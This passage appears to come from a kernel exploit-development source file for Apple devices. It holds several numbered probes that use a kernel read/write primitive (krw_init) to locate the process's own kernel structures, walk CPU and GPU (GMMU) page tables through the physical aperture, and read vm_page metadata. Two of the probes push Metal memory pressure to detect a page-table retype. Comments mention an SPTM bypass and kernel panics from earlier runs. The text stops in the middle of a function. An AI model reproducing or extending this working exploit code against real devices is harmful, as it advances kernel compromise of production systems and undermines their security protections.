            const uint64_t tm = 0x0000ffffffffc000ULL;
            uint64_t gl0 = (gva >> 36) & 0x7ff, gl1 = (gva >> 25) & 0x7ff, gl2 = (gva >> 14) & 0x7ff;
            uint64_t groot[2048]; memset(groot, 0, sizeof groot);
            if (!VMGuardAlias(gpuRootPA, rootPA, delta, firstPnum, count, groot, 0x4000, "gpu-root")) {
                PLog(@"GPU root read skipped"); PLog(@"GMMU_WALK22 done");
                UATWriteReport(@"gmmu_walk22.log"); exit(0);
            }
            int gnz = 0;
            for (int i = 0; i < 2048; ++i) if (groot[i]) gnz++;
            PLog(@"GPUROOT nz=%d gva idx l0=%llu l1=%llu l2=%llu", gnz, gl0, gl1, gl2);
            int shown = 0;
            for (int i = 0; i < 2048 && shown < 12; ++i)
                if (groot[i]) { PLog(@"  groot[%4d]=%016llx", i, groot[i]); shown++; }
            uint64_t e0 = groot[gl0];
            PLog(@"L0 groot[%llu]=%016llx", gl0, e0);
            if ((e0 & 3) == 3) {
                uint64_t l1tbl[2048]; memset(l1tbl, 0, sizeof l1tbl);
                if (VMGuardAlias(e0 & tm, rootPA, delta, firstPnum, count, l1tbl, 0x4000, "gpu-l1")) {
                    int l1nz = 0;
                    for (int i = 0; i < 2048; ++i) if (l1tbl[i]) l1nz++;
                    uint64_t e1 = l1tbl[gl1];
                    PLog(@"L1 nz=%d l1[%llu]=%016llx", l1nz, gl1, e1);
                    for (int i = 0; i < 2048 && i < 8; ++i) if (l1tbl[i]) PLog(@"  l1[%4d]=%016llx", i, l1tbl[i]);
                    if ((e1 & 3) == 3) {
                        uint64_t l2tbl[2048]; memset(l2tbl, 0, sizeof l2tbl);
                        if (VMGuardAlias(e1 & tm, rootPA, delta, firstPnum, count, l2tbl, 0x4000, "gpu-l2")) {
                            int l2nz = 0;
                            for (int i = 0; i < 2048; ++i) if (l2tbl[i]) l2nz++;
                            uint64_t e2 = l2tbl[gl2];
                            PLog(@"L2 nz=%d l2[%llu]=%016llx", l2nz, gl2, e2);
                            for (int i = 0; i < 2048 && i < 8; ++i) if (l2tbl[i]) PLog(@"  l2[%4d]=%016llx", i, l2tbl[i]);
                            if ((e2 & 3) == 3) {
                                uint64_t leafPA = e2 & tm;
                                uint64_t word = 0;
                                BOOL ok = VMGuardAlias(leafPA, rootPA, delta, firstPnum, count, &word, 8, "gpu-leaf");
                                PLog(@"LEAF e2=%#llx pa=%#llx ok=%d word=%#llx cpuCanary=%#llx match=%d",
                                     e2, leafPA, ok, word, ((uint64_t*)buf.contents)[0],
                                     word == ((uint64_t*)buf.contents)[0] ? 1 : 0);
                            }
                        }
                    }
                }
            }
            PLog(@"GMMU_WALK22 done");
            UATWriteReport(@"gmmu_walk22.log");
            exit(0);
        }
    });
}
__attribute__((constructor(127)))
static void GmmuWalk22Ctor(void){ GmmuWalk22Entry(); }

// ============================================================================
// VMPAGE_TRACK23: read vm_page metadata (qs/wire/flags) for our Metal buffer's
//   physical page and confirm CPU/GPU share the same PA. Read-only, no writes.
//   vm_page stride 0x40; fields (from 16e sptm_bypass): +0x1c objp(u32),
//   +0x20 offset(u64), +0x28 wire(u16), +0x2a qs(u8), +0x2b flags(u8),
//   +0x2c busy(u32), +0x3c pp(u32).
// ============================================================================
static void VmpageTrack23Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--vmpage-track23") == 0) hit = YES;
    if (!hit && getenv("VMPAGE_TRACK23") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"VMPAGE_TRACK23 begin pid=%d", getpid());
            UATWriteReport(@"vmpage_track23.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0; if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);
            uint64_t rootVA = 0, rootPA = 0;
            RawRead(pmap, &rootVA, 8);
            RawRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;

            uint32_t firstPnum = 0; uint64_t pagesEnd = 0, pagesPtr = 0;
            RawRead(0xfffffe0007e80000ULL + slide, &firstPnum, 4);
            RawRead(0xfffffe0007e80008ULL + slide, &pagesEnd, 8);
            RawRead(0xfffffe0007e80010ULL + slide, &pagesPtr, 8);
            uint32_t count = (uint32_t)((pagesEnd - pagesPtr) / 0x40);
            PLog(@"ROOT rootVA=%#llx rootPA=%#llx delta=%#llx", rootVA, rootPA, delta);
            PLog(@"VMGLOB firstPnum=%#x count=%u pagesPtr=%#llx", firstPnum, count, pagesPtr);

            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            id<MTLCommandQueue> q = [dev newCommandQueue];
            id<MTLBuffer> buf = [dev newBufferWithLength:65536 options:MTLResourceStorageModeShared];
            uint64_t uva = (uint64_t)buf.contents;
            uint64_t gva = (uint64_t)buf.gpuAddress;
            uint64_t canary = 0xCAFE23232323BEEFULL;
            ((uint64_t *)buf.contents)[0] = canary;
            NSError *err = nil;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void k(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ if(g==0) o[0] ^= 0x1; }\n";
            id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
            id<MTLComputePipelineState> pso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"k"] error:&err] : nil;
            if (pso) {
                id<MTLCommandBuffer> cb = [q commandBuffer];
                id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                [en setComputePipelineState:pso];
                [en setBuffer:buf offset:0 atIndex:0];
                [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                [en endEncoding]; [cb commit]; [cb waitUntilCompleted];
            }
            PLog(@"BUF userVA=%#llx gpuVA=%#llx canary=%#llx", uva, gva, ((uint64_t*)buf.contents)[0]);

            // user page table walk -> user PA
            const uint64_t tm = 0x0000ffffffffc000ULL;
            uint64_t ue0=0, ue1=0, ue2=0;
            RawRead(rootVA + ((uva>>36)&0x7ff)*8, &ue0, 8);
            if ((ue0&3)==3) {
                RawRead((ue0&tm)+delta + ((uva>>25)&0x7ff)*8, &ue1, 8);
                if ((ue1&3)==3) RawRead((ue1&tm)+delta + ((uva>>14)&0x7ff)*8, &ue2, 8);
            }
            uint64_t userPA = (ue2&3)==3 ? (ue2 & tm) : 0;
            PLog(@"USER walk e0=%#llx e1=%#llx e2=%#llx userPA=%#llx", ue0, ue1, ue2, userPA);

            // GPU page table walk -> GPU leaf PA
            uint64_t TTBAT = 0;
            RawRead(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
            uint64_t w[128]; memset(w, 0, sizeof w);
            for (int i = 0; i < 128; ++i) RawRead(TTBAT + (uint64_t)i * 8, &w[i], 8);
            int slot = -1;
            for (int c = 0; c < 64; ++c) if (w[c*2] & 1) slot = c;
            uint64_t gpuRootPA = w[slot*2] & 0x3FFFFFFC000ULL;
            uint64_t groot[2048]; memset(groot, 0, sizeof groot);
            RawRead(gpuRootPA + delta, groot, 0x4000);
            uint64_t gl0=(gva>>36)&0x7ff, gl1=(gva>>25)&0x7ff, gl2=(gva>>14)&0x7ff;
            uint64_t ge0 = groot[gl0], ge1=0, ge2=0;
            if ((ge0&3)==3) {
                uint64_t l1t[2048]; memset(l1t,0,sizeof l1t);
                RawRead((ge0&tm)+delta, l1t, 0x4000);
                ge1 = l1t[gl1];
                if ((ge1&3)==3) {
                    uint64_t l2t[2048]; memset(l2t,0,sizeof l2t);
                    RawRead((ge1&tm)+delta, l2t, 0x4000);
                    ge2 = l2t[gl2];
                }
            }
            uint64_t gpuPA = (ge2&3)==3 ? (ge2 & tm) : 0;
            PLog(@"GPU walk ctx=%d ge0=%#llx ge1=%#llx ge2=%#llx gpuPA=%#llx", slot, ge0, ge1, ge2, gpuPA);
            PLog(@"PA compare userPA=%#llx gpuPA=%#llx same=%d", userPA, gpuPA, userPA==gpuPA?1:0);

            // read vm_page metadata for both PAs
            for (int k = 0; k < 2; ++k) {
                uint64_t pa = k == 0 ? userPA : gpuPA;
                if (!pa) continue;
                uint64_t pnum = pa >> 14;
                if (pnum < firstPnum || pnum >= (uint64_t)firstPnum + count) {
                    PLog(@"VMPAGE %s pa=%#llx out of range", k==0?"user":"gpu", pa);
                    continue;
                }
                uint64_t meta = pagesPtr + (pnum - firstPnum) * 0x40ULL;
                uint64_t raw[8]; memset(raw, 0, sizeof raw);
                BOOL ok = RawRead(meta, raw, 64);
                uint32_t objp = (uint32_t)(raw[3] >> 32) & 0xffffffff; // +0x1c
                uint64_t off = raw[4];                                    // +0x20
                uint16_t wire = (uint16_t)(raw[5] & 0xffff);              // +0x28
                uint8_t qs = (uint8_t)((raw[5] >> 16) & 0xff);            // +0x2a
                uint8_t fl = (uint8_t)((raw[5] >> 24) & 0xff);            // +0x2b
                uint32_t busy = (uint32_t)(raw[5] >> 32) & 0xffffffff;    // +0x2c
                PLog(@"VMPAGE %s pa=%#llx pnum=%#llx idx=%llu meta=%#llx ok=%d qs=%u(sp=%u lop=%u canon=%u) wire=%u fl=%#x busy=%#x objp=%#x",
                     k==0?"user":"gpu", pa, pnum, pnum - firstPnum, meta, ok,
                     qs & 0xf, (qs>>4)&3, (qs>>6)&1, (qs>>7)&1, wire, fl, busy, objp);
                PLog(@"VMPAGE %s raw: %016llx %016llx %016llx %016llx %016llx %016llx %016llx %016llx",
                     k==0?"user":"gpu", raw[0], raw[1], raw[2], raw[3], raw[4], raw[5], raw[6], raw[7]);
            }
            PLog(@"VMPAGE_TRACK23 done");
            UATWriteReport(@"vmpage_track23.log");
            exit(0);
        }
    });
}
__attribute__((constructor(128)))
static void VmpageTrack23Ctor(void){ VmpageTrack23Entry(); }

// ============================================================================
// VMPAGE_RETYPE24: PT_LANDED detector v1.
//   Keep our GPU-mapped MTLBuffer page (qs=14 vmp_iopl_wired) tracked while
//   we push memory pressure with 16MB Private MTLBuffer chunks (mem_pressure
//   v8 recipe) and sample its vm_page metadata (qs/wire/flags) after each
//   chunk. Detect any transition out of qs=14 (e.g. qs=1/2/3/4) or page
//   content change (PTE-like) via the user PTE / GPU leaf PA.
//   Reads only; pressure allocations are standard Metal buffers released at
//   the end. Launch with env VMPAGE_RETYPE24=1.
// ============================================================================
static void VmpageRetype24Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--vmpage-retype24") == 0) hit = YES;
    if (!hit && getenv("VMPAGE_RETYPE24") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"VMPAGE_RETYPE24 begin pid=%d", getpid());
            UATWriteReport(@"vmpage_retype24.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0; if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);
            uint64_t rootVA = 0, rootPA = 0;
            RawRead(pmap, &rootVA, 8);
            RawRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;
            uint32_t firstPnum = 0; uint64_t pagesEnd = 0, pagesPtr = 0;
            RawRead(0xfffffe0007e80000ULL + slide, &firstPnum, 4);
            RawRead(0xfffffe0007e80008ULL + slide, &pagesEnd, 8);
            RawRead(0xfffffe0007e80010ULL + slide, &pagesPtr, 8);
            uint32_t count = (uint32_t)((pagesEnd - pagesPtr) / 0x40);
            PLog(@"ROOT rootVA=%#llx rootPA=%#llx delta=%#llx firstPnum=%#x count=%u",
                 rootVA, rootPA, delta, firstPnum, count);

            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            id<MTLCommandQueue> q = [dev newCommandQueue];
            // victim: one 16KB page (Shared) touched on GPU
            id<MTLBuffer> buf = [dev newBufferWithLength:16384 options:MTLResourceStorageModeShared];
            uint64_t uva = (uint64_t)buf.contents;
            uint64_t gva = (uint64_t)buf.gpuAddress;
            uint64_t canary = 0xCAFE24242424BEEFULL;
            for (int i = 0; i < 2048; ++i) ((uint64_t *)buf.contents)[i] = canary;
            NSError *err = nil;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void k(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ if(g==0) o[0] ^= 0x1; }\n";
            id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
            id<MTLComputePipelineState> pso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"k"] error:&err] : nil;
            if (pso) {
                id<MTLCommandBuffer> cb = [q commandBuffer];
                id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                [en setComputePipelineState:pso];
                [en setBuffer:buf offset:0 atIndex:0];
                [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                [en endEncoding]; [cb commit]; [cb waitUntilCompleted];
            }
            PLog(@"BUF userVA=%#llx gpuVA=%#llx canary=%#llx", uva, gva, ((uint64_t*)buf.contents)[0]);

            // resolve victim user PA via walk
            const uint64_t tm = 0x0000ffffffffc000ULL;
            uint64_t ue0=0, ue1=0, ue2=0;
            RawRead(rootVA + ((uva>>36)&0x7ff)*8, &ue0, 8);
            if ((ue0&3)==3) {
                RawRead((ue0&tm)+delta + ((uva>>25)&0x7ff)*8, &ue1, 8);
                if ((ue1&3)==3) RawRead((ue1&tm)+delta + ((uva>>14)&0x7ff)*8, &ue2, 8);
            }
            uint64_t victimPA = (ue2&3)==3 ? (ue2 & tm) : 0;
            PLog(@"VICTIM userPA=%#llx", victimPA);
            if (!victimPA) { PLog(@"victim PA walk fail"); exit(5); }

            #define VMPAGE_SAMPLE(tag) do { \
                uint64_t pn = victimPA >> 14; \
                if (pn >= firstPnum && pn < (uint64_t)firstPnum + count) { \
                    uint64_t meta = pagesPtr + (pn - firstPnum) * 0x40ULL; \
                    uint64_t raw[8]; memset(raw, 0, sizeof raw); \
                    BOOL ok = RawRead(meta, raw, 64); \
                    uint8_t qs = (uint8_t)((raw[5] >> 16) & 0xff); \
                    uint16_t wire = (uint16_t)(raw[5] & 0xffff); \
                    PLog(@"SAMPLE %s qs=%u wire=%u ok=%d raw2=%016llx raw3=%016llx raw5=%016llx", \
                         tag, qs & 0xf, wire, ok, raw[2], raw[3], raw[5]); \
                } \
            } while (0)

            VMPAGE_SAMPLE("t0");
            int64_t lvl0 = 0; size_t lsz = sizeof lvl0;
            sysctlbyname("kern.memorystatus_level", &lvl0, &lsz, NULL, 0);
            PLog(@"LVL start=%lld", (long long)lvl0);

            // pressure: 16MB Private chunks filled via blit (mem_pressure v8 recipe)
            NSMutableArray *hold = [NSMutableArray array];
            id<MTLBuffer> src1m = [dev newBufferWithLength:(1<<20) options:MTLResourceStorageModeShared];
            memset(src1m.contents, 0x5A, 1<<20);
            int reached = 0;
            for (int r = 0; r < 320; ++r) {
                id<MTLBuffer> P = [dev newBufferWithLength:(16<<20) options:MTLResourceStorageModePrivate];
                if (!P) { PLog(@"RAMP alloc FAIL r=%d", r); break; }
                {
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    id<MTLBlitCommandEncoder> be = [cb blitCommandEncoder];
                    NSUInteger total = P.length, off = 0, srcLen = src1m.length;
                    while (off < total) {
                        NSUInteger chunk = MIN(srcLen, total - off);
                        [be copyFromBuffer:src1m sourceOffset:0 toBuffer:P destinationOffset:off size:chunk];
                        off += chunk;
                    }
                    [be endEncoding]; [cb commit]; [cb waitUntilCompleted];
                    if (cb.status != MTLCommandBufferStatusCompleted) { PLog(@"RAMP blit FAIL r=%d status=%lu", r, (unsigned long)cb.status); break; }
                }
                [hold addObject:P];
                if (r % 4 == 3) {
                    int64_t lvl = 0; size_t sz = sizeof lvl;
                    sysctlbyname("kern.memorystatus_level", &lvl, &sz, NULL, 0);
                    if (r % 16 == 15) VMPAGE_SAMPLE("ramp");
                    if (lvl < 25) { reached = 1; PLog(@"RAMP PRESSURE REACHED r=%d lvl=%lld held=%luMB", r, (long long)lvl, (unsigned long)(r+1)*16); break; }
                }
            }
            PLog(@"RAMP done reached=%d", reached);
            VMPAGE_SAMPLE("after-ramp");
            // hold a bit and sample
            for (int t = 0; t < 10; ++t) {
                usleep(200000);
                VMPAGE_SAMPLE("hold");
                int64_t lvl = 0; size_t sz = sizeof lvl;
                sysctlbyname("kern.memorystatus_level", &lvl, &sz, NULL, 0);
                if (t % 5 == 4) PLog(@"HOLD lvl=%lld", (long long)lvl);
            }
            VMPAGE_SAMPLE("end");
            [hold removeAllObjects];
            PLog(@"VMPAGE_RETYPE24 done");
            UATWriteReport(@"vmpage_retype24.log");
            exit(0);
        }
    });
}
__attribute__((constructor(129)))
static void VmpageRetype24Ctor(void){ VmpageRetype24Entry(); }

// ============================================================================
// APERTURE_BOUNDS25: zero-risk read of the kernel physical-aperture bounds.
//   RETYPE24 panicked ("Unexpected fault in kernel physical aperture") on a
//   user pmap L1 table page at PA 0x102ca5b0000 (~1035.2GiB). The panic helper
//   at 0xfffffe000adb3a5c..0xadb3dac compares the candidate PA against three
//   globals:
//     0xfffffe0007e817a0   (checked first, b.hs -> panic)
//     0xfffffe0007e80e18
//     0xfffffe0007ec0c70
//   Reading a kernel VA global is always safe through krw (no physmap alias
//   involved). This probe reads them plus vm_pages, and also dumps a small
//   window around each global so the surrounding structure is visible.
//   NO alias reads at all. Launch with env APERTURE_BOUNDS25=1.
// ============================================================================
static void ApertureBounds25Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--aperture-bounds25") == 0) hit = YES;
    if (!hit && getenv("APERTURE_BOUNDS25") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"APERTURE_BOUNDS25 begin pid=%d", getpid());
            UATWriteReport(@"aperture_bounds25.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            PLog(@"SLIDE=%#llx kernelBase=%#llx", slide, krw_info().kernelBase);

            // vm_pages (same boot)
            uint32_t firstPnum = 0; uint64_t pagesEnd = 0, pagesPtr = 0;
            RawRead(0xfffffe0007e80000ULL + slide, &firstPnum, 4);
            RawRead(0xfffffe0007e80008ULL + slide, &pagesEnd, 8);
            RawRead(0xfffffe0007e80010ULL + slide, &pagesPtr, 8);
            uint32_t count = (uint32_t)((pagesEnd - pagesPtr) / 0x40);
            PLog(@"VMGLOB firstPnum=%#x count=%u range=[%#llx,%#llx)",
                 firstPnum, count, (uint64_t)firstPnum << 14,
                 (uint64_t)(firstPnum + count) << 14);

            // candidate aperture globals referenced by the panic helper
            struct { const char *name; uint64_t va; } g[] = {
                {"7e817a0 (first check)", 0xfffffe0007e817a0ULL},
                {"7e80e18",               0xfffffe0007e80e18ULL},
                {"7ec0c70",               0xfffffe0007ec0c70ULL},
                {"7e80e10",               0xfffffe0007e80e10ULL},
                {"7efb0f58",              0xfffffe0007efbf58ULL},
                {"7efb0f60",              0xfffffe0007efbf60ULL},
                {"7efb0fa0",              0xfffffe0007efbfa0ULL},
            };
            for (size_t i = 0; i < sizeof(g)/sizeof(g[0]); ++i) {
                uint64_t v = 0;
                BOOL ok = RawRead(g[i].va + slide, &v, 8);
                PLog(@"APERT %-24s @%#llx ok=%d val=%#llx", g[i].name,
                     g[i].va + slide, ok, v);
            }

            // dump 8 qwords around each candidate so structure is visible
            uint64_t pages[3] = {0xfffffe0007e817a0ULL, 0xfffffe0007e80e18ULL, 0xfffffe0007ec0c70ULL};
            for (int k = 0; k < 3; ++k) {
                uint64_t base = (pages[k] - 0x20) + slide;
                for (int j = 0; j < 9; ++j) {
                    uint64_t v = 0;
                    BOOL ok = RawRead(base + (uint64_t)j * 8, &v, 8);
                    PLog(@"DUMP[%d] %#llx ok=%d %016llx", k, base + (uint64_t)j * 8, ok, v);
                }
            }
            PLog(@"APERTURE_BOUNDS25 done");
            UATWriteReport(@"aperture_bounds25.log");
            exit(0);
        }
    });
}
__attribute__((constructor(130)))
static void ApertureBounds25Ctor(void){ ApertureBounds25Entry(); }

// ============================================================================
// VMPAGE_RETYPE26: PT_LANDED detector v2 — aperture-guarded.
//
//   RETYPE24 panicked ("Unexpected fault in kernel physical aperture",
//   far=0xfffffdf2bc528400 == PA 0x102ca5b0400 read through delta). APERTURE_
//   BOUNDS25 (same boot) read the classifier globals cleanly:
//     0x7e817a0 -> 0xfffffdf000000000   (physmap window floor)
//     0x7e80e10 -> 0xfffffe0066e04000   (physmap window ceil)
//   and empirically, across 6 boots: every successful alias read had
//   PA <= 0x1023cf08000 (1032.95GiB); both panics had PA >= 0x102ca5b0000
//   (1035.16GiB). So the populated-aperture edge is in (1032.95, 1035.16) GiB.
//   This probe therefore guards EVERY alias read at ALIAS_MAX_PA = 1033GiB,
//   and if a victim's page-table path leaves the guard it retains the buffer
//   and retries with fresh allocations (each 32MB dummy pushes a new L2
//   table) until it finds an in-guard path.
//
//   PT_LANDED detection itself no longer needs any alias read of the leaf:
//   the victim PA comes from the PTE, and the vm_page metadata (qs/wire) is
//   read through pagesPtr, a plain kernel VA. qs=14 (vmp_iopl_wired) leaving
//   14 under pressure == retype candidate.
//
//   Launch with env VMPAGE_RETYPE26=1 [ALIAS_MAX_PA=<hex>].
// ============================================================================
static void VmpageRetype26Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--vmpage-retype26") == 0) hit = YES;
    if (!hit && getenv("VMPAGE_RETYPE26") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"VMPAGE_RETYPE26 begin pid=%d", getpid());
            UATWriteReport(@"vmpage_retype26.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0; if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);
            uint64_t rootVA = 0, rootPA = 0;
            RawRead(pmap, &rootVA, 8);
            RawRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;
            uint32_t firstPnum = 0; uint64_t pagesEnd = 0, pagesPtr = 0;
            RawRead(0xfffffe0007e80000ULL + slide, &firstPnum, 4);
            RawRead(0xfffffe0007e80008ULL + slide, &pagesEnd, 8);
            RawRead(0xfffffe0007e80010ULL + slide, &pagesPtr, 8);
            uint32_t count = (uint32_t)((pagesEnd - pagesPtr) / 0x40);
            PLog(@"ROOT rootVA=%#llx rootPA=%#llx delta=%#llx", rootVA, rootPA, delta);
            PLog(@"VMGLOB firstPnum=%#x count=%u pagesPtr=%#llx",
                 firstPnum, count, pagesPtr);

            // empirically derived aperture ceiling (see header comment)
            uint64_t guard = 0x10240000000ULL;   // 1033 GiB
            const char *genv = getenv("ALIAS_MAX_PA");
            if (genv) { uint64_t g = 0; if (sscanf(genv, "%llx", (unsigned long long *)&g) == 1 && g) guard = g; }
            PLog(@"GUARD alias PA ceiling = %#llx (%.3f GiB)", guard, (double)guard / 1073741824.0);

            const uint64_t tm = 0x0000ffffffffc000ULL;
            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            id<MTLCommandQueue> q = [dev newCommandQueue];
            NSError *err = nil;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void k(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ if(g==0) o[0] ^= 0x1; }\n";
            id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
            id<MTLComputePipelineState> pso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"k"] error:&err] : nil;

            NSMutableArray *keep = [NSMutableArray array];   // retains all attempts
            id<MTLBuffer> victim = nil;
            uint64_t uva = 0, victimPA = 0, l1pa = 0, l2pa = 0;
            int attempts = 0;
            for (int a = 0; a < 48 && !victimPA; ++a) {
                attempts = a + 1;
                id<MTLBuffer> b = [dev newBufferWithLength:16384 options:MTLResourceStorageModeShared];
                if (!b) { PLog(@"ATT%d alloc FAIL", a); break; }
                [keep addObject:b];
                uint64_t v = (uint64_t)b.contents;
                uint64_t canary = 0xCAFE26262626BEEFULL;
                for (int i = 0; i < 2048; ++i) ((uint64_t *)b.contents)[i] = canary;
                if (pso) {
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                    [en setComputePipelineState:pso];
                    [en setBuffer:b offset:0 atIndex:0];
                    [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                    [en endEncoding]; [cb commit]; [cb waitUntilCompleted];
                }
                uint64_t ue0=0, ue1=0, ue2=0;
                if (!RawRead(rootVA + ((v>>36)&0x7ff)*8, &ue0, 8)) { PLog(@"ATT%d l0 read fail", a); continue; }
                if ((ue0&3)!=3) { PLog(@"ATT%d e0 invalid %#llx", a, ue0); continue; }
                uint64_t p1 = ue0 & tm;
                if (p1 >= guard) { PLog(@"ATT%d L1 tbl PA=%#llx out of guard (skip)", a, p1); 
                                  (void)[dev newBufferWithLength:(32<<20) options:MTLResourceStorageModePrivate]; continue; }
                if (!RawRead(p1 + delta + ((v>>25)&0x7ff)*8, &ue1, 8)) { PLog(@"ATT%d l1 alias read fail", a); continue; }
                if ((ue1&3)!=3) { PLog(@"ATT%d e1 invalid %#llx", a, ue1); continue; }
                uint64_t p2 = ue1 & tm;
